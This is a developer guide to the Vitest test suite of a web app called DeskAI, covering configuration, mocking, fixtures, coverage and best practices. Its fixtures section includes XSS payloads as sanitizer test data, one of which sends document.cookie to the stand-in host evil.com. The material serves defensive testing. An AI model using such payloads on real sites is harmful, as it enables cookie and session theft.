# Testing with Vitest

Comprehensive guide to the testing infrastructure in DeskAI.

## Overview

DeskAI uses [Vitest](https://vitest.dev/) as the test framework, chosen for:
- ⚡ Fast execution with native ESM support
- 🔌 Compatible with Jest APIs
- ⚛️ Built-in support for React Testing Library
- 📊 Coverage reporting

## Test Structure

```
tests/
├── setup.ts                 # Global test setup
├── fixtures.ts              # Shared test data
├── fixtures/                # Test data files
│   ├── xss-payloads.json
│   ├── sql-injections.json
│   └── ...
├── unit/                    # Unit tests
│   ├── auth.test.ts
│   ├── validation-schemas.test.ts
│   ├── rate-limit.test.ts
│   ├── sanitize.test.ts
│   └── ...
└── integration/             # Integration tests
    ├── security.test.ts
    ├── rag-pipeline.test.ts
    └── ...
```

## Running Tests

```bash
# Run all tests
npm run test

# Run tests once (CI mode)
npm run test:run

# Run with coverage
npm run test:coverage

# Watch mode (development)
npm run test:watch

# Interactive UI
npm run test:ui

# Specific test files
npm run test:run -- tests/unit/validation-schemas.test.ts

# By pattern
npm run test:run -- --grep "validation"
```

## Configuration

`vitest.config.ts`:

```typescript
import { defineConfig } from 'vitest/config';
import react from '@vitejs/plugin-react';
import path from 'path';

export default defineConfig({
  plugins: [react()],
  test: {
    environment: 'jsdom',
    globals: true,
    setupFiles: ['./tests/setup.ts'],
    include: ['tests/**/*.test.ts', 'tests/**/*.test.tsx'],
    exclude: ['node_modules', '.next', 'dist'],
    coverage: {
      provider: 'v8',
      reporter: ['text', 'json', 'html'],
    },
  },
  resolve: {
    alias: {
      '@': path.resolve(__dirname, '.'),
    },
  },
});
```

## Test Setup

`tests/setup.ts`:

```typescript
import { beforeAll, afterAll, afterEach, vi } from 'vitest';
import '@testing-library/jest-dom/vitest';

beforeAll(() => {
  // Mock environment variables
  process.env.NEXT_PUBLIC_SUPABASE_URL = 'https://test.supabase.co';
  process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY = 'test-anon-key';
  process.env.OPENAI_API_KEY = 'test-openai-key';
});

afterAll(() => {
  vi.clearAllMocks();
});

afterEach(() => {
  vi.resetAllMocks();
});

// Mock fetch globally
global.fetch = vi.fn();

// Silence console in tests
vi.spyOn(console, 'log').mockImplementation(() => {});
vi.spyOn(console, 'warn').mockImplementation(() => {});
```

## Writing Tests

### Unit Test Example

```typescript
// tests/unit/validation-schemas.test.ts
import { describe, it, expect } from 'vitest';
import { loginSchema } from '@/lib/utils/sanitize';

describe('loginSchema', () => {
  it('should validate correct credentials', () => {
    const result = loginSchema.safeParse({
      email: 'user@example.com',
      password: 'password123',
    });
    expect(result.success).toBe(true);
  });

  it('should reject invalid email', () => {
    const result = loginSchema.safeParse({
      email: 'not-an-email',
      password: 'password123',
    });
    expect(result.success).toBe(false);
  });

  it('should normalize email to lowercase', () => {
    const result = loginSchema.safeParse({
      email: 'USER@EXAMPLE.COM',
      password: 'password123',
    });
    expect(result.success).toBe(true);
    if (result.success) {
      expect(result.data.email).toBe('user@example.com');
    }
  });
});
```

### Component Test Example

```typescript
// tests/unit/settings-page.test.tsx
import { describe, it, expect, vi } from 'vitest';
import { render, screen, fireEvent } from '@testing-library/react';
import { SettingsPage } from '@/components/SettingsPage';

vi.mock('@/hooks/useSettings', () => ({
  useSettings: () => ({
    settings: { theme: 'dark' },
    updateSetting: vi.fn(),
    isLoading: false,
  }),
}));

describe('SettingsPage', () => {
  it('should render current settings', () => {
    render(<SettingsPage />);
    expect(screen.getByText('dark')).toBeInTheDocument();
  });

  it('should update settings on change', async () => {
    const { updateSetting } = require('@/hooks/useSettings').useSettings();
    render(<SettingsPage />);
    
    fireEvent.click(screen.getByRole('button', { name: 'Toggle Theme' }));
    
    expect(updateSetting).toHaveBeenCalledWith('theme', 'light');
  });
});
```

### Integration Test Example

```typescript
// tests/integration/security.test.ts
import { describe, it, expect } from 'vitest';
import { sanitizeInput, escapeHtml } from '@/lib/utils/sanitize';

describe('XSS Prevention', () => {
  it('should escape HTML special characters', () => {
    const result = escapeHtml('<script>alert("xss")</script>');
    expect(result).toBe('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;');
  });

  it('should sanitize input with full pipeline', () => {
    const malicious = '  <script>bad</script>Hello  ';
    const clean = sanitizeInput(malicious);
    expect(clean).not.toContain('<script>');
  });
});
```

## Test Categories

### Security Tests

**Location:** `tests/unit/validation-schemas.test.ts`, `tests/integration/security.test.ts`

Test coverage for:
- ✅ Authentication schemas (login, create user, password)
- ✅ AI request schemas (chat, stream)
- ✅ Ticket schemas (create, update)
- ✅ Evaluation schemas
- ✅ XSS prevention
- ✅ SQL injection prevention
- ✅ Input sanitization

### Rate Limiting Tests

**Location:** `tests/unit/rate-limit.test.ts`

Test coverage for:
- ✅ Allows requests under limit
- ✅ Blocks requests over limit
- ✅ Independent tracking per IP
- ✅ Window reset behavior
- ✅ Brute force protection
- ✅ Security scenarios

### AI/RAG Tests

**Location:** `tests/unit/prompts.test.ts`, `tests/integration/rag-pipeline.test.ts`

Test coverage for:
- ✅ Prompt generation
- ✅ Brand masking rules
- ✅ Intent detection
- ✅ Semantic search
- ✅ Entity extraction

## Mocking

### Mock External Services

```typescript
import { vi } from 'vitest';

// Mock Supabase
vi.mock('@/lib/db/supabase', () => ({
  supabase: {
    from: vi.fn().mockReturnThis(),
    select: vi.fn().mockReturnThis(),
    eq: vi.fn().mockResolvedValue({ data: [], error: null }),
  },
}));

// Mock OpenAI
vi.mock('@/lib/ai', () => ({
  openaiProvider: vi.fn(),
  isOpenAIConfigured: () => true,
}));
```

### Mock Hooks

```typescript
vi.mock('@/hooks/useAuth', () => ({
  useAuth: () => ({
    user: { id: '1', email: 'test@test.com', role: 'admin' },
    isAuthenticated: true,
    isLoading: false,
  }),
}));
```

### Mock Environment

```typescript
beforeEach(() => {
  vi.stubEnv('OPENAI_API_KEY', 'test-key');
});

afterEach(() => {
  vi.unstubAllEnvs();
});
```

## Fixtures

### Using Test Fixtures

```typescript
// tests/fixtures.ts
export const testTicket = {
  id: '123e4567-e89b-12d3-a456-426614174000',
  customer_name: 'Test User',
  message_text: 'Test message',
  status: 'open',
};

export const xssPayloads = [
  '<script>alert(1)</script>',
  '<img onerror="alert(1)" src="x">',
  '<svg onload="alert(1)">',
];
```

### JSON Fixtures

```json
// tests/fixtures/xss-payloads.json
[
  "<script>document.location='http://evil.com/?c='+document.cookie</script>",
  "<img src=x onerror=alert(1)>",
  "<svg onload=alert(1)>"
]
```

## Coverage

### View Coverage

```bash
npm run test:coverage
```

Coverage report is generated in `coverage/` folder.

### Coverage Targets

| Metric | Target | Current |
|--------|--------|---------|
| Statements | 80% | ~75% |
| Branches | 70% | ~65% |
| Functions | 80% | ~78% |
| Lines | 80% | ~75% |

### Improving Coverage

Focus on testing:
1. Critical paths (auth, validation, security)
2. Edge cases
3. Error handling
4. User interactions

## Best Practices

### 1. Descriptive Test Names

```typescript
// Good
it('should reject password shorter than 6 characters', () => {});

// Bad
it('password test', () => {});
```

### 2. One Assertion Per Concept

```typescript
// Good
it('should validate email format', () => {
  expect(schema.safeParse({ email: 'invalid' }).success).toBe(false);
});

it('should normalize email to lowercase', () => {
  expect(schema.safeParse({ email: 'USER@EXAMPLE.COM' }).data.email).toBe('user@example.com');
});

// Avoid: Multiple unrelated assertions
it('should do everything', () => {
  expect(a).toBe(1);
  expect(b).toBe(2);
  expect(c).toBe(3);
});
```

### 3. Arrange-Act-Assert Pattern

```typescript
it('should create ticket with valid data', async () => {
  // Arrange
  const ticketData = { customer_name: 'John', message_text: 'Help' };
  
  // Act
  const result = await createTicketAction(ticketData);
  
  // Assert
  expect(result.success).toBe(true);
  expect(result.data).toHaveProperty('id');
});
```

### 4. Test Edge Cases

```typescript
describe('Edge Cases', () => {
  it('should handle empty input', () => {});
  it('should handle very long input', () => {});
  it('should handle special characters', () => {});
  it('should handle null values', () => {});
});
```

### 5. Keep Tests Independent

```typescript
// Each test should set up its own state
beforeEach(() => {
  vi.clearAllMocks();
});

// Don't rely on test order
```

## Current Test Stats

```
Test Files:  26 total (1 skipped)
Tests:       1093 total (1052 passed, 41 skipped)
Duration:    ~22 seconds
```

## Related Documentation

- [Input Validation](./validation.md) - Zod schemas
- [Rate Limiting](./rate-limiting.md) - Request throttling
- [Security Overview](./README.md) - Overall security strategy
